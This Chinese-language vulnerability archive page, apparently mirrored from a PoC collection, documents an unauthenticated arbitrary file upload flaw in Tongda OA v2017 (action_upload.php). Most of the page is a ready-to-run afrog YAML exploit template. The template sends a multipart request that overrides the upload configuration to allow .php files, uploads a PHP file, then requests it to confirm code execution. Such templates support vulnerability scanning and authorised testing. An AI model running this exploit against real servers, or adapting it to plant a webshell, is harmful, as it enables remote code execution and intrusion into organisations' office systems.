---
title: 'tongda-v2017-uploadfile: 通达OA v2017 action_upload.php 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA v2017
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-v2017-uploadfile.yaml
biupoc_url: https://poc.biu.life/ti/Z2yWnbbEj4VXjF5fwDJZLJiyroVABv-CeF4W94woFAuaAiCVhIlT-hCe73U6czzIpTcb2PS4z8ThsCfYQRhChCcRrMhOQtmrwXC21-FFB5Bl5e1WdqdJE4nbShOAez119en4Wl9S
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v2017-action_upload.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/tongda/tongda-oa-action-upload-file-upload.yaml
- https://cn-sec.com/archives/1265261.html
- https://developer.aliyun.com/article/1214328
- https://cloud.tencent.com/developer/article/1856837
- https://vuls.vercel.app/PeiQi/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20action_upload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-action-uploadfile.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20action_upload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
---

# tongda-v2017-uploadfile: 通达OA v2017 action_upload.php 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z2yWnbbEj4VXjF5fwDJZLJiyroVABv-CeF4W94woFAuaAiCVhIlT-hCe73U6czzIpTcb2PS4z8ThsCfYQRhChCcRrMhOQtmrwXC21-FFB5Bl5e1WdqdJE4nbShOAez119en4Wl9S) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA v2017
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA v2017 action_upload.php 文件过滤不足且无需后台权限，导致任意文件上传漏洞app="TDXK-通达OA"

## PoC

```yaml
id: tongda-v2017-uploadfile

info:
  name: 通达OA v2017 action_upload.php 任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    通达OA v2017 action_upload.php 文件过滤不足且无需后台权限，导致任意文件上传漏洞
    app="TDXK-通达OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20action_upload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html

set:
  randstr: randomLowercase(6)
  num: randomInt(1000, 10000)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /module/ueditor/php/action_upload.php?action=uploadfile
      headers:
        Content-Type: multipart/form-data; boundary=----------WebKitFormBoundary{{rboundary}}
      body: "\
        ------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"CONFIG[fileFieldName]\"\r\n\
        \r\n\
        ffff\r\n\
        ------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"CONFIG[fileMaxSize]\"\r\n\
        \r\n\
        1000000000\r\n\
        ------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"CONFIG[filePathFormat]\"\r\n\
        \r\n\
        {{randstr}}\r\n\
        ------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"CONFIG[fileAllowFiles][]\"\r\n\
        \r\n\
        .php\r\n\
        ------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"ffff\"; filename=\"test.php\"\r\n\
        Content-Type: application/octet-stream\r\n\
        \r\n\
        <?php echo md5({{num}});unlink(__FILE__);?>\r\n\
        ------------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"mufile\"\r\n\
        \r\n\
        submit\r\n\
        ------------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{randstr}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(md5(string(num))))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_tongda-v2017-uploadfile-通达oa-v2017-action-upload-php-任意文件上传漏洞.yaml`](../../pocs/2025/2025_tongda-v2017-uploadfile-通达oa-v2017-action-upload-php-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-v2017-uploadfile.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v2017-action_upload.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/tongda/tongda-oa-action-upload-file-upload.yaml
- https://cn-sec.com/archives/1265261.html
- https://developer.aliyun.com/article/1214328
- https://cloud.tencent.com/developer/article/1856837
- https://vuls.vercel.app/PeiQi/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20action_upload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-action-uploadfile.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20action_upload.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
